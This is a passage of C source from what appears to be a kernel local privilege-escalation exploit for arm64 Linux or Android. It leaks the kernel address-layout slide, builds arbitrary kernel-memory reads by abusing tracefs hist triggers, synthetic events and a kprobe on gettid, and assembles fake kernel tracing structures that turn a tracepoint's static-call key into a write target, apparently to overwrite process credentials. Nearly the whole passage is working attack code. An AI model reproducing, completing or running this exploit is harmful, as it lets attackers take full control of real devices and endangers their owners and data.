				if (len > (1 << 19)) break;
			}
			close(fd);
		}
		for (base = 0; base + 4096 <= len; base += 4096) leak_page(buf, len, base);
		free(buf);
	}
	for (i = 0; i < nVOC; i++)
		if (VOC[i].n > best) { best = VOC[i].n; best_slide = VOC[i].s; }
	if (best < 4) { printf("leak: no consistent slide (best=%d)\n", best); return -1; }
	g_slide = best_slide;
	printf("slide=0x%lx _text=0x%lx votes=%d\n", best_slide, 0xffffffc008000000UL + best_slide, best);
	return 0;
}
/* ---------- kernel read via tracefs hist ---------- */
static long g_kr_ms, g_kr_n;
static long g_kf_ok, g_kf_fail, g_kf_many_ok, g_kf_many_fail;
static long g_rd_setup, g_rd_fire, g_rd_read, g_rd_clean;
static int g_gate_round, g_gate_fast;
/* per-callsite read accounting: set g_site before the call, kr_batch bumps it */
enum { SITE_OTHER = 0, SITE_H1, SITE_FPOWER, SITE_H3, SITE_GATE, SITE_KREAD, SITE_VERIFYFULL, SITE_MAX };
static int g_site;
static long g_site_n[SITE_MAX];
static const char *g_site_name[SITE_MAX] = { "other", "named_h1", "find_fpower", "find_h3", "gate", "kread", "verify_full" };
static long _rd_now(void){ struct timespec t; clock_gettime(CLOCK_MONOTONIC,&t); return t.tv_sec*1000L+t.tv_nsec/1000000L; }
static int kr_batch_once(unsigned long addr, unsigned char out[9])
{
	long _t0 = now_ms(), _r0 = _rd_now(), _rt[10];
	int _ri = 0, rdt = getenv("EK_RDT") != NULL;
	char hist[768], cmdbuf[800], *trace;
	int i, got = -1;
	static int hbv_ready;
	static int bufsized;
	if (!bufsized) {
		/* the trace file is a per-CPU ring dump: at the default 1410 KB/CPU the
		 * 128 KB readback turns every kr_batch into a ~2 s operation.  64 KB is
		 * plenty for one hbv record and makes the read ~20x cheaper. */
		wf(TR "/buffer_size_kb", "8");
		bufsized = 1;
	}
	if (!hbv_ready) {
		wf(SYN, "!hbv");
		if (wf(SYN, "hbv char[] s0 char[] s1 char[] s2 char[] s3 char[] s4 "
			  "char[] s5 char[] s6 char[] s7 char[] s8") == 0)
			hbv_ready = 1;
	}
	long _p0 = _rd_now(), _p1;
	wf(RSS, "enable_event:synthetic:hbv");
	if (rdt) _rt[_ri++] = _rd_now();
	snprintf(hist, sizeof hist, "hist:keys=common_pid");
	for (i = 0; i < 9; i++) {
		size_t n = strlen(hist);
		snprintf(hist + n, sizeof hist - n, ":p%d=0x%lx", i, addr + i);
	}
	{
		size_t n = strlen(hist);
		snprintf(hist + n, sizeof hist - n,
			 ":onmatch(kmem.rss_stat).hbv($p0,$p1,$p2,$p3,$p4,$p5,$p6,$p7,$p8)"
			 " if common_pid == %d", (int)getpid());
	}
	if (wf(RSS, hist) < 0) goto out;
	if (rdt) _rt[_ri++] = _rd_now();
	_p1 = _rd_now(); g_rd_setup += _p1 - _p0;
	wf_trunc(TRACEF, "");
	wf(ENABLE, "1\n");
	wf(TON, "1\n");
	fire_page();
	wf(ENABLE, "0\n");
	wf(TON, "0\n");
	g_rd_fire += _rd_now() - _p1;
	if (rdt) _rt[_ri++] = _rd_now();
	_p1 = _rd_now();
	trace = malloc(1 << 17);
	if (trace && rf(TRACEF, trace, 1 << 17) > 0) {
		g_rd_read += _rd_now() - _p1;
		_p1 = _rd_now();
		;
		char *m = NULL, *p, *q;
		for (q = trace; (q = strstr(q, "hbv: ")) != NULL; q++) m = q;
		if (m && !strncmp(m + 5, "s0=", 3)) {
			p = m + 8;
			for (i = 0; i < 9; i++) {
				char sep[16];
				snprintf(sep, sizeof sep, " s%d=", i + 1);
				if (i < 8) {
					char *z = strstr(p, sep);
					if (!z) break;
					out[i] = (z == p) ? 0 : (unsigned char)*p;
					p = z + strlen(sep);
				} else {
					char *z = strchr(p, '\n');
					if (!z) z = p + strlen(p);
					out[i] = (z == p) ? 0 : (unsigned char)*p;
				}
			}
			if (i == 9) got = 0;
		}
	}
	free(trace);
	if (rdt) _rt[_ri++] = _rd_now();
	snprintf(cmdbuf, sizeof cmdbuf, "!%s", hist);
	wf(RSS, "!enable_event:synthetic:hbv");
	if (rdt) { _rt[_ri++] = _rd_now(); }
	wf(RSS, cmdbuf);
	if (rdt) { _rt[_ri++] = _rd_now(); }
	wf(RSS, "disable_event:synthetic:hbv");
	if (rdt) { _rt[_ri++] = _rd_now(); }
	fire_page();
	if (rdt) { _rt[_ri++] = _rd_now(); }
	wf(RSS, "!disable_event:synthetic:hbv");
	if (rdt) {
		_rt[_ri++] = _rd_now();
		if (_ri >= 9)
			printf("  rdt: en+=%ld hist+=%ld fire=%ld rd+parse=%ld en-=%ld hist-=%ld dis+=%ld fpg=%ld dis-=%ld tot=%ld\n",
			       _rt[0] - _r0, _rt[1] - _rt[0], _rt[2] - _rt[1], _rt[3] - _rt[2],
			       _rt[4] - _rt[3], _rt[5] - _rt[4], _rt[6] - _rt[5], _rt[7] - _rt[6],
			       _rt[8] - _rt[7], _rt[8] - _r0);
	}
out:
	g_kr_ms += now_ms() - _t0;
	g_kr_n++;
	if (g_site > 0 && g_site < SITE_MAX) g_site_n[g_site]++;
	return got;
}
/* wide slow read: 16 pointers -> 16 consecutive bytes (two qwords + zero).
 * The onmatch param count is capped at 16 by the kernel (17+ rejected), so 16
 * is the widest hist read; it halves the number of tracefs hist add/removes
 * when two adjacent qwords are needed (verify_quick / htd_complete). */
static int kr_wide_once(unsigned long addr, unsigned char out[16])
{
	long _t0 = now_ms();
	char hist[1024], cmdbuf[1100], *trace;
	int i, got = -1;
	static int hbw_ready;
	if (!hbw_ready) {
		wf(SYN, "!hbw");
		if (wf(SYN, "hbw char[] s0 char[] s1 char[] s2 char[] s3 char[] s4 "
			  "char[] s5 char[] s6 char[] s7 char[] s8 char[] s9 char[] s10 "
			  "char[] s11 char[] s12 char[] s13 char[] s14 char[] s15") == 0)
			hbw_ready = 1;
		if (!hbw_ready) return -1;
	}
	wf(RSS, "enable_event:synthetic:hbw");
	{
		size_t n = 0;
		n += (size_t)snprintf(hist + n, sizeof hist - n, "hist:keys=common_pid");
		for (i = 0; i < 16; i++)
			n += (size_t)snprintf(hist + n, sizeof hist - n, ":p%d=0x%lx", i, addr + i);
		n += (size_t)snprintf(hist + n, sizeof hist - n,
			":onmatch(kmem.rss_stat).hbw($p0,$p1,$p2,$p3,$p4,$p5,$p6,$p7,$p8,$p9,$p10,$p11,$p12,$p13,$p14,$p15)"
			" if common_pid == %d", (int)getpid());
	}
	if (wf(RSS, hist) < 0) goto out;
	wf_trunc(TRACEF, "");
	wf(ENABLE, "1\n");
	wf(TON, "1\n");
	fire_page();
	wf(ENABLE, "0\n");
	wf(TON, "0\n");
	trace = malloc(1 << 17);
	if (trace && rf(TRACEF, trace, 1 << 17) > 0) {
		char *m = NULL, *p, *q;
		for (q = trace; (q = strstr(q, "hbw: ")) != NULL; q++) m = q;
		if (m && !strncmp(m + 5, "s0=", 3)) {
			p = m + 8;
			for (i = 0; i < 16; i++) {
				char sep[16];
				snprintf(sep, sizeof sep, " s%d=", i + 1);
				if (i < 15) {
					char *z = strstr(p, sep);
					if (!z) break;
					out[i] = (z == p) ? 0 : (unsigned char)*p;
					p = z + strlen(sep);
				} else {
					char *z = strchr(p, '\n');
					if (!z) z = p + strlen(p);
					out[i] = (z == p) ? 0 : (unsigned char)*p;
				}
			}
			if (i == 16) got = 0;
		}
	}
	free(trace);
	snprintf(cmdbuf, sizeof cmdbuf, "!%s", hist);
	wf(RSS, "!enable_event:synthetic:hbw");
	wf(RSS, cmdbuf);
	wf(RSS, "disable_event:synthetic:hbw");
	fire_page();
	wf(RSS, "!disable_event:synthetic:hbw");
out:
	g_kr_ms += now_ms() - _t0;
	g_kr_n++;
	if (g_site > 0 && g_site < SITE_MAX) g_site_n[g_site]++;
	return got;
}
static int kr_wide(unsigned long addr, unsigned char out[16])
{
	int i, r = -1;
	for (i = 0; i < 4; i++) {
		r = kr_wide_once(addr, out);
		if (r == 0) return 0;
		usleep(20000);
	}
	return r;
}

/* the reference retries a failed read four times (20 ms apart): a single
 * transient miss otherwise aborts a whole chain, e.g. find_task at startup */
static int kr_batch(unsigned long addr, unsigned char out[9])
{
	int i, r = -1;
	for (i = 0; i < 4; i++) {
		r = kr_batch_once(addr, out);
		if (r == 0) return 0;
		usleep(20000);
	}
	return r;
}


/* ---- persistent kprobe reader (route B) -------------------------------
 * One kprobe on __arm64_sys_gettid dereferences args[1] with the kernel's own
 * probe_mem_read(): no hist, no synthetic event, no 99163 involved.  Each read
 * is one gettid syscall per 8 bytes plus a single trace read.  The filter is
 * mandatory: every thread calls gettid and its regs[1] holds leftover garbage.
 */
static int g_kfast;		/* 0 = untried, 1 = ready, -1 = unavailable */
static int g_kfast_force;	/* set after creds: enable without EK_KFAST */
static int g_kfast_tid;

static void kfast_cleanup(void)
{
	if (g_kfast != 1) return;
	wf("/sys/kernel/tracing/events/kprobes/ekread/enable", "0");
	wf("/sys/kernel/tracing/dynamic_events", "-:kprobes/ekread");
	g_kfast = -1;
}

static int kfast_init(void)
{
	char cmd[256];
	if (g_kfast) return g_kfast > 0 ? 0 : -1;
	if (!g_kfast_force) {
		const char *e = getenv("EK_KFAST");
		if (!e || e[0] == '0') { g_kfast = -1; return -1; }
	}
	g_kfast = -1;
	g_kfast_tid = (int)syscall(178);
	snprintf(cmd, sizeof cmd,
		 "p:kprobes/ekread __arm64_sys_gettid v=+0(+8(%%x0)):x64");
	if (wf("/sys/kernel/tracing/dynamic_events", cmd) < 0) return -1;
	snprintf(cmd, sizeof cmd, "common_pid == %d", g_kfast_tid);
	wf("/sys/kernel/tracing/events/kprobes/ekread/filter", cmd);
	if (wf("/sys/kernel/tracing/events/kprobes/ekread/enable", "1") < 0) {
		wf("/sys/kernel/tracing/dynamic_events", "-:kprobes/ekread");
		return -1;
	}
	g_kfast = 1;
	atexit(kfast_cleanup);
	printf("kfast: persistent kprobe reader ready (tid=%d)\n", g_kfast_tid);
	return 0;
}

static int kfast_read(unsigned long addr, unsigned char *out, int len)
{
	static char buf[1 << 16];
	int chunks = (len + 7) / 8, i, n;
	char *q;
	int rdt = getenv("EK_RDT") != NULL;
	long t0 = _rd_now(), t1, t2, t3, t4, t5, t6;

	if (kfast_init() != 0) return -1;
	wf_trunc("/sys/kernel/tracing/trace", "");
	t1 = _rd_now();
	wf("/sys/kernel/tracing/tracing_on", "1\n");
	t2 = _rd_now();
	for (i = 0; i < chunks; i++)
		(void)syscall(178, 0, addr + (unsigned long)i * 8);
	t3 = _rd_now();
	wf("/sys/kernel/tracing/tracing_on", "0\n");
	t4 = _rd_now();
	n = rf("/sys/kernel/tracing/trace", buf, sizeof buf - 1);
	t5 = _rd_now();
	if (n <= 0) return -1;
	buf[n] = 0;
	q = buf;
	for (i = 0; i < chunks; i++) {
		unsigned long v;
		char *p2 = strstr(q, "v=0x");
		if (!p2) { if (rdt) printf("  krdt: FAIL n=%d chunks=%d\n", n, chunks); return -1; }
		v = strtoul(p2 + 4, NULL, 16);
		memcpy(out + i * 8, &v, 8);
		q = p2 + 4;
	}
	t6 = _rd_now();
	if (rdt) printf("  krdt: trunc=%ld on=%ld sys=%ld off=%ld read=%ld parse=%ld tot=%ld n=%d\n",
			t1 - t0, t2 - t1, t3 - t2, t4 - t3, t5 - t4, t6 - t5, t6 - t0, n);
	return 0;
}

/* batched kprobe read: n arbitrary qwords with n gettid syscalls and ONE trace
 * read (the kprobe dereferences the second syscall argument).  Only usable once
 * the kprobe reader is up (after the permissive write). */
static int kfast_read_many(const unsigned long *addrs, unsigned long *out, int n)
{
	static char buf[1 << 17];
	int i, cnt;
	char *q;
	if (n <= 0 || n > 32) return -1;
	if (kfast_init() != 0) return -1;
	wf_trunc("/sys/kernel/tracing/trace", "");
	wf("/sys/kernel/tracing/tracing_on", "1\n");
	for (i = 0; i < n; i++)
		(void)syscall(178, 0, addrs[i]);
	wf("/sys/kernel/tracing/tracing_on", "0\n");
	cnt = rf("/sys/kernel/tracing/trace", buf, sizeof buf - 1);
	if (cnt <= 0) { g_kf_many_fail++; if (g_timing) printf("  kmany n=%d FAIL rf=%d\n", n, cnt); return -1; }
	buf[cnt] = 0;
	q = buf;
	for (i = 0; i < n; i++) {
		char *p2 = strstr(q, "v=0x");
		if (!p2) { g_kf_many_fail++; if (g_timing) printf("  kmany n=%d FAIL got=%d/%d (trace %d bytes)\n", n, i, n, cnt); return -1; }
		out[i] = strtoul(p2 + 4, NULL, 16);
		q = p2 + 4;
	}
	g_kf_many_ok++;
	if (g_timing) printf("  kmany n=%d ok (trace %d bytes)\n", n, cnt);
	return 0;
}

/* ---- persistent hist poller (cheap reader for one fixed address) --------
 * kr_batch_once() builds and tears down a 9-pointer hist for every 8 bytes
 * (two hist_trigger_data allocations, ~10 tracefs writes: 100ms-1.6s per
 * read on the phone).  The capture poll always reads the same address
 * (pay+0xE0), so the hist is built once per prep and each poll is only
 * trunc/tracing_on/fire/tracing_off/read. */
static int g_pf_ok;
static long g_pf_t[5]; static int g_pf_n;
static int g_pf_fd = -1;
static int g_pf_len;
static char g_pf_rm[800];
static unsigned char g_pf_trace[1 << 16];

static int pfast_setup(unsigned long addr)
{
	char hist[768];
	int i;
	size_t n;
	wf(TR "/buffer_size_kb", "8");
	if (wf(SYN, "hbv char[] s0 char[] s1 char[] s2 char[] s3 char[] s4 "
		  "char[] s5 char[] s6 char[] s7 char[] s8") != 0)
		wf(SYN, "hbv char[] s0 char[] s1 char[] s2 char[] s3 char[] s4 "
		   "char[] s5 char[] s6 char[] s7 char[] s8");
	if (g_pf_fd >= 0) { close(g_pf_fd); g_pf_fd = -1; }
	g_pf_len = 0;
	snprintf(hist, sizeof hist, "hist:keys=common_pid");
	for (i = 0; i < 9; i++) {
		n = strlen(hist);
		snprintf(hist + n, sizeof hist - n, ":p%d=0x%lx", i, addr + i);
	}
	n = strlen(hist);
	snprintf(hist + n, sizeof hist - n,
		 ":onmatch(kmem.rss_stat).hbv($p0,$p1,$p2,$p3,$p4,$p5,$p6,$p7,$p8)"
		 " if common_pid == %d", (int)getpid());
	/* hbv's own `enable` file is root-only, so the synthetic event has to be
	 * enabled the same way the slow reader does it: an enable_event trigger
	 * before our hist and a disable_event trigger after it.  The order is
	 * what matters (registration order = trigger walk order); putting the
	 * pair in front of the hist made every poll miss. */
	if (wf(RSS, "enable_event:synthetic:hbv") < 0) return -1;
	if (wf(RSS, hist) < 0) { wf(RSS, "!enable_event:synthetic:hbv"); return -1; }
	snprintf(g_pf_rm, sizeof g_pf_rm, "!%s", hist);
	wf(RSS, "disable_event:synthetic:hbv");
	g_pf_ok = 1;
	return 0;
}

static void pfast_cleanup(void)
{
	if (!g_pf_ok) return;
	g_pf_ok = 0;
	wf(RSS, g_pf_rm);
	wf(RSS, "!enable_event:synthetic:hbv");
	wf(RSS, "!disable_event:synthetic:hbv");
}

/* returns 0 and the 8 bytes at the configured address */
static int pfast_read8(unsigned char out[8])
{
	static char buf[1 << 16];
	char *m = NULL, *q, *p;
	int i;
	if (!g_pf_ok) return -1;
	{
		long a = now_ms(), b;
		ssize_t n;
		int fd = g_pf_fd;
		wf(TON, "1\n"); b = now_ms(); g_pf_t[1] += b - a; a = b;
		fire_page(); b = now_ms(); g_pf_t[2] += b - a; a = b;
		wf(TON, "0\n"); b = now_ms(); g_pf_t[3] += b - a; a = b;
		g_pf_n++;
		if (fd < 0) {
			fd = open(TR "/trace_pipe", O_RDONLY | O_NONBLOCK);
			if (fd < 0) return -1;
			g_pf_fd = fd;
		}
		/* trace_pipe is a consuming reader: only records since the last read */
		for (;;) {
			n = read(fd, (char *)g_pf_trace + g_pf_len, sizeof g_pf_trace - 1 - g_pf_len);
			if (n <= 0) break;
			g_pf_len += (int)n;
			if (g_pf_len >= (int)sizeof g_pf_trace - 1) break;
			if (memchr((char *)g_pf_trace + g_pf_len - n, '\n', n)) break;
		}
		g_pf_t[4] += now_ms() - a;
		if (g_pf_len <= 0) return -1;
		/* only complete lines are parsed; a partial tail waits for the next poll */
		{
			char *nl = memrchr(g_pf_trace, '\n', g_pf_len);
			if (!nl) return -1;
			memcpy(buf, g_pf_trace, nl - (char *)g_pf_trace + 1); buf[nl - (char *)g_pf_trace + 1] = 0;
			g_pf_len -= (int)(nl - (char *)g_pf_trace + 1);
			memmove(g_pf_trace, nl + 1, g_pf_len);
		}
	}
	for (q = buf; (q = strstr(q, "hbv: ")) != NULL; q++) m = q;
	if (!m || strncmp(m + 5, "s0=", 3)) return -1;
	p = m + 8;
	for (i = 0; i < 8; i++) {
		char sep[16];
		snprintf(sep, sizeof sep, " s%d=", i + 1);
		{
			char *z = strstr(p, sep);
			if (!z) return -1;
			out[i] = (z == p) ? 0 : (unsigned char)*p;
			p = z + strlen(sep);
		}
	}
	return 0;
}

static int pfast_read64(unsigned long *out)
{
	unsigned char b[8];
	unsigned long v = 0;
	int i;
	if (pfast_read8(b)) return -1;
	for (i = 0; i < 8; i++) v |= (unsigned long)b[i] << (8 * i);
	*out = v;
	return 0;
}

static int kr64(unsigned long addr, unsigned long *out)
{
	unsigned char b[9];
	int r;
	if (g_kfast == 1 || getenv("EK_KFAST")) {
		if (kfast_read(addr, b, 8) == 0) {
			unsigned long v = 0;
			int i;
			g_kf_ok++;
			for (i = 0; i < 8; i++) v |= (unsigned long)b[i] << (8 * i);
			*out = v;
			return 0;
		}
		g_kf_fail++;
		if (g_timing && g_kf_fail <= 3)
			printf("  kfail: addr=0x%lx (falling back to slow read)\n", addr);
	}
	for (r = 0; r < 5; r++) {
		if (kr_batch(addr, b) == 0) {
			unsigned long v = 0;
			int i;
			for (i = 0; i < 8; i++) v |= (unsigned long)b[i] << (8 * i);
			*out = v;
			return 0;
		}
		usleep(15000);
	}
	return -1;
}
/* Read n qwords given their addresses.  Two adjacent qwords (a[i+8]) go through
 * one 16-byte wide read; everything else is a plain kr64.  Used by the slow
 * (pre-permissive) verify_quick / htd_complete paths. */
static int kr_read_set(const unsigned long *a, unsigned long *out, int n)
{
	int i, j, done[32];
	if (n <= 0 || n > 32) return -1;
	for (i = 0; i < n; i++) done[i] = 0;
	for (i = 0; i < n; i++) {
		if (done[i]) continue;
		j = -1;
		for (int k = i + 1; k < n; k++) if (!done[k] && a[k] == a[i] + 8) { j = k; break; }
		if (j >= 0) {
			unsigned char b[16];
			if (kr_wide(a[i], b) != 0) return -1;
			memcpy(&out[i], b, 8);
			memcpy(&out[j], b + 8, 8);
			done[i] = done[j] = 1;
		} else {
			if (kr64(a[i], &out[i]) != 0) return -1;
			done[i] = 1;
		}
	}
	return 0;
}
static int kread(unsigned long addr, unsigned char *out, int len)
{
	unsigned char b[9];
	int off = 0;
	if ((g_kfast == 1 || getenv("EK_KFAST")) && kfast_read(addr, out, len) == 0) return 0;
	while (off < len) {
		int chunk, i, t, ok = 0;
		if (len - off >= 9) {
			unsigned char w[16];
			for (t = 0; t < 4 && !ok; t++) { ok = (kr_wide(addr + off, w) == 0); if (!ok) usleep(15000); }
			if (!ok) return -1;
			chunk = len - off > 16 ? 16 : len - off;
			for (i = 0; i < chunk; i++) out[off + i] = w[i];
		} else {
			for (t = 0; t < 5 && !ok; t++) { ok = (kr_batch(addr + off, b) == 0); if (!ok) usleep(15000); }
			if (!ok) return -1;
			chunk = len - off;
			for (i = 0; i < chunk; i++) out[off + i] = b[i];
		}
		off += chunk;
	}
	return 0;
}
static int kstr(unsigned long addr, char *out, int len)
{
	unsigned char b[9];
	int i, t, ok = 0;
	for (t = 0; t < 5 && !ok; t++) { ok = (kr_batch(addr, b) == 0); if (!ok) usleep(15000); }
	if (!ok) return -1;
	for (i = 0; i < 9 && i < len - 1; i++) out[i] = b[i];
	out[i] = 0;
	return 0;
}

/* ---------- payload ---------- */
struct oldcred {
	unsigned long ptr, security, user, user_ns, ucounts, group;
	unsigned int id[8];		/* uid,gid,suid,sgid,euid,egid,fsuid,fsgid */
	unsigned int securebits;
};

/* What we copied out of the live H3 hist_trigger_data; verify_full() reads
 * these back so "the slot holds our object" also means "our object is
 * internally consistent". */
struct htd_ref {
	unsigned long f[HTD_FIELDS_MAX];	/* complete fields[] image */
	unsigned nf, nv, nk, nvars, nsort;
};

/* Copy the *field prologue* of the live H3 hist_trigger_data (0x00..0xDF) into
 * the fake image, then force every container counter to 0.
 *
 * Why the prologue and not zeros: the delete path really does walk it -
 *   create_var_field("synthetic_val") -> find_var(new, fake_file, name) ->
 *   find_var_field(fake_htd) -> for_each_hist_field(i, fake_htd)
 * so fields[]/n_fields have to describe a real array, and the array has to be
 * the H3 one (that is what makes hist_trigger_match() succeed as well).
 *
 * Why the counters: 0x100.. is reused by the fake file/call/class/cred, so the
 * real pointer arrays cannot be carried over - zero the counts and no ref /
 * action / field_var / field_var_hist / save_var walk can ever follow them. */
static int htd_complete(unsigned char *b, unsigned long src, struct htd_ref *r)
{
	unsigned long w = 0, f = 0;
	unsigned i, nf;

	unsigned long v_nv = 0, v_nf = 0, v_nvstr = 0, v_nsort = 0, v_sort[2] = {0, 0};
	unsigned long v_fields[HTD_FIELDS_MAX];
	int batched = 0;

	memset(r, 0, sizeof *r);
	if (!src) return -1;
	if (g_kfast == 1) {
		/* one syscall batch + one trace read for the whole htd image */
		unsigned long ad[6 + HTD_FIELDS_MAX], bv[6 + HTD_FIELDS_MAX];
		ad[0] = src + HTD_NVALS; ad[1] = src + HTD_NFIELDS; ad[2] = src + HTD_NVARSTR;
		ad[3] = src + HTD_NSORTK; ad[4] = src + HTD_SORTK; ad[5] = src + HTD_SORTK + 8;
		for (i = 0; i < HTD_FIELDS_MAX; i++) ad[6 + i] = src + HTD_FIELDS + 8 * i;
		if (kfast_read_many(ad, bv, 6 + HTD_FIELDS_MAX) == 0) {
			v_nv = bv[0]; v_nf = bv[1]; v_nvstr = bv[2]; v_nsort = bv[3];
			v_sort[0] = bv[4]; v_sort[1] = bv[5];
			for (i = 0; i < HTD_FIELDS_MAX; i++) v_fields[i] = bv[6 + i];
			batched = 1;
		}
		if (g_timing) printf("  htd: batch %s\n", batched ? "ok" : "FAIL -> per-read");
	}
	if (!batched) {
		unsigned long ad[4], vv[4];
		ad[0] = src + HTD_NVALS; ad[1] = src + HTD_NFIELDS;
		ad[2] = src + HTD_NVARSTR; ad[3] = src + HTD_NSORTK;
		if (kr_read_set(ad, vv, 4) == 0) {
			v_nv = vv[0]; v_nf = vv[1]; v_nvstr = vv[2]; v_nsort = vv[3];
		} else {
			if (kr64(src + HTD_NVALS, &v_nv)) return -1;
			if (kr64(src + HTD_NFIELDS, &v_nf)) return -1;
			if (kr64(src + HTD_NVARSTR, &v_nvstr)) return -1;
			if (kr64(src + HTD_NSORTK, &v_nsort)) return -1;
		}
	}
	w = v_nv;	/* n_vals | n_keys */
	r->nv = (unsigned)w;
	r->nk = (unsigned)(w >> 32);
	w = v_nf;	/* n_fields | n_vars */
	nf = (unsigned)w;
	r->nvars = (unsigned)(w >> 32);
	/* The field array is the part find_var() actually walks.  Keep the
	 * copied image self-consistent instead of accepting a partial or stale
	 * object and then letting the delete path dereference it. */
	if (nf == 0 || nf > HTD_FIELDS_MAX || r->nv > nf ||
	    r->nk > nf - r->nv || r->nv + r->nk != nf) {
		printf("  htd: invalid counts vals=%u keys=%u fields=%u vars=%u\n",
		       r->nv, r->nk, nf, r->nvars);
		return -1;
	}
	r->nf = nf;
	p32(b, HTD_NVALS, r->nv);
	p32(b, HTD_NKEYS, r->nk);
	p32(b, HTD_NFIELDS, r->nf);
	p32(b, HTD_NVARS, r->nvars);
	w = v_nvstr;	/* n_var_str | key_size */
	p32(b, HTD_NVARSTR, (unsigned)w);
	p32(b, HTD_KEYSZ, (unsigned)(w >> 32));
	if (r->nvars > HTD_FIELDS_MAX) {
		printf("  htd: n_vars=%u out of range\n", r->nvars);
		return -1;
	}
	r->nsort = (unsigned)v_nsort;
	if (r->nsort > 2) {
		printf("  htd: n_sort_keys=%u out of range\n", r->nsort);
		return -1;
	}
	p32(b, HTD_NSORTK, r->nsort);
	for (i = 0; i < r->nsort; i++) {
		if (batched) w = v_sort[i];
		else if (kr64(src + HTD_SORTK + 8 * i, &w)) return -1;
		p64(b, HTD_SORTK + 8 * i, w);
	}
	if (!batched && nf > 0 && nf <= HTD_FIELDS_MAX) {
		/* slow path: the nf field pointers as one wide-read set (pairs adjacent) */
		unsigned long fa[HTD_FIELDS_MAX];
		for (i = 0; i < nf; i++) fa[i] = src + HTD_FIELDS + 8 * i;
		if (kr_read_set(fa, v_fields, (int)nf) == 0) batched = 2;
		if (g_timing) printf("  htd: wide %s\n", batched == 2 ? "ok" : "FAIL -> per-read");
	}
	for (i = 0; i < nf; i++) {
		if (batched == 1 || batched == 2) f = v_fields[i];
		else if (kr64(src + HTD_FIELDS + 8 * i, &f)) { printf("  htd: fields[%u] is not a live pointer\n", i); return -1; }
		if (!f) {
			printf("  htd: fields[%u] is not a live pointer\n", i);
			return -1;
		}
		p64(b, HTD_FIELDS + 8 * i, f);
		r->f[i] = f;
	}
	/* sanitised containers: counts 0, pointers stay NULL from the memset */
	p32(b, HTD_NVARREF, 0);
	p32(b, HTD_NACT, 0);
	p32(b, HTD_NFVAR, 0);
	p32(b, HTD_NFVARSTR, 0);
	p32(b, HTD_NFVH, 0);
	p64(b, HTD_ATTRS, 0);
	p64(b, HTD_MAP, 0);
	b[HTD_ENABLE_TS] = 0;
	b[HTD_REMOVE] = 1;
	return 0;
}

static int build_payload(unsigned char *b, unsigned long pay, unsigned long h3t,
			  unsigned long h3priv, const unsigned char *trig,
			  unsigned long T, unsigned long V,
			  const struct oldcred *old, int with_cred, struct htd_ref *ref)
{
	int i;
	memset(b, 0, PAYLOAD_LEN);
	memset(ref, 0, sizeof *ref);
	if (g_fullhtd && htd_complete(b, h3priv, ref)) {
		printf("  htd: prologue copy failed (h3priv=0x%lx)\n", h3priv);
		return -1;
	}
	p64(b, 0x0E0, pay + 0x100);			/* htd->event_file */
	/* fake trace_event_file @0x100 */
	p64(b, 0x110, pay + 0x200);			/* event_call */
	p64(b, 0x128, S_GLOBAL_TRACE);			/* tr */
	if (g_realtrig) {
		/* head -> guard -> real H3 node.  The guard is not a hist trigger
		 * (fake cmd_ops->trigger_type != ETT_EVENT_HIST) so both match loops
		 * skip it, and its ->filter makes update_cond_flag() stop at once. */
		p64(b, 0x138, pay + GUARD_OFF + EVD_LIST);
		p64(b, 0x140, pay + GUARD_OFF + EVD_LIST);
		p64(b, GUARD_OFF + EVD_CMDOPS, pay + FCMD_OFF);
		p64(b, GUARD_OFF + EVD_FILTER, 1);	/* any non-NULL filter */
		p64(b, GUARD_OFF + EVD_LIST, h3t + EVD_LIST);
		p64(b, GUARD_OFF + EVD_LIST + 8, pay + 0x138);
		p32(b, FCMD_OFF + EC_TRIGGER_TYPE, 0);	/* ETT_NONE, not ETT_EVENT_HIST */
	} else {
		/* closed loop: head -> node -> head.  Nothing outside the skb is
		 * ever reachable, so a walk that does not break early still ends. */
		p64(b, 0x138, pay + TRIG_OFF + EVD_LIST);
		p64(b, 0x140, pay + TRIG_OFF + EVD_LIST);
	}
	p32(b, 0x148, g_flags);				/* ENABLED|SOFT_DISABLED */
	p32(b, 0x150, 1);				/* sm_ref */
	p32(b, 0x154, 1);				/* tm_ref */
	/* fake trace_event_call @0x200 */
	p64(b, 0x210, pay + 0x300);			/* class */
	p64(b, 0x218, pay + 0x580);			/* tp */
	p32(b, 0x270, 0x10);				/* TRACE_EVENT_FL_TRACEPOINT */
	/* fake trace_event_class @0x300 */
	p64(b, 0x300, pay + 0x540);			/* system */
	p64(b, 0x308, g_probe0 ? 0 : pay + 0x5F0);	/* probe (EK_PROBE0: skip array scan) */
	p64(b, 0x318, S_TE_REG_JT ? S_TE_REG_JT : S_TRACE_EVENT_REG);	/* reg: must be the kCFI stub */
	p64(b, 0x330, pay + 0x3A0);			/* fields */
	p64(b, 0x338, pay + 0x3A0);
	/* fake ftrace_event_field @0x3A0 */
	p64(b, 0x3A0, pay + 0x330);
	p64(b, 0x3A8, pay + 0x330);
	p64(b, 0x3B0, pay + 0x560);			/* name "val" */
	p64(b, 0x3B8, pay + 0x570);			/* type "int" */
	p32(b, 0x3C0, 0);
	p32(b, 0x3C4, 16);
	p32(b, 0x3C8, 4);
	p32(b, 0x3CC, 1);
	/* fake tracepoint @0x580 */
	p64(b, 0x580, pay + 0x520);			/* name */
	p64(b, 0x598, T);				/* static_call_key -> write target */
	p64(b, 0x5A8, V);				/* iterator -> written value */
	/* funcs[] moved off 0x010: fields[2..] of the fake htd live there and
	 * hist_trigger_match() compares them, so the tracepoint array must not
	 * clobber the field pointers.  0x620 sits in save_vars[] (n_save_vars=0).
	 * With tracepoint_func[] at 0x620, container_of(old, tp_probes,
	 * probes[0]) is pay+0x610; keep fake event_trigger_ops away from 0x610/0x618. */
	p64(b, 0x5C0, pay + 0x620);			/* funcs */
	p64(b, 0x620, pay + 0x5F0);			/* funcs[0].func */
	p64(b, 0x628, pay + 0x100 + (g_nofunc ? 8 : 0));	/* funcs[0].data (EK_NOFUNC: mismatch) */
	p32(b, 0x630, 0);				/* funcs[0].prio; funcs[1].func stays 0 */
	/* fabricated event_trigger_data: keeps every list walk inside our skb */
	if (!g_realtrig) {
		if (trig && !g_fullhtd)
			memcpy(b + TRIG_OFF, trig, TRIG_LEN);
		/* the node has to look like a hist trigger to the match loops
		 * (cmd_ops->trigger_type == ETT_EVENT_HIST) ... */
		p64(b, TRIG_OFF + EVD_CMDOPS, S_TRIGGER_HIST_CMD);
		/* ... but its ->ops is ours, with ->free == NULL, so
		 * unregister_trigger() unlinks the node and never calls
		 * event_hist_trigger_free(): H3 and its hist_field objects stay
		 * alive, no freed node is left behind on the real power file, and
		 * fields[] in the fake htd keeps pointing at live memory. */
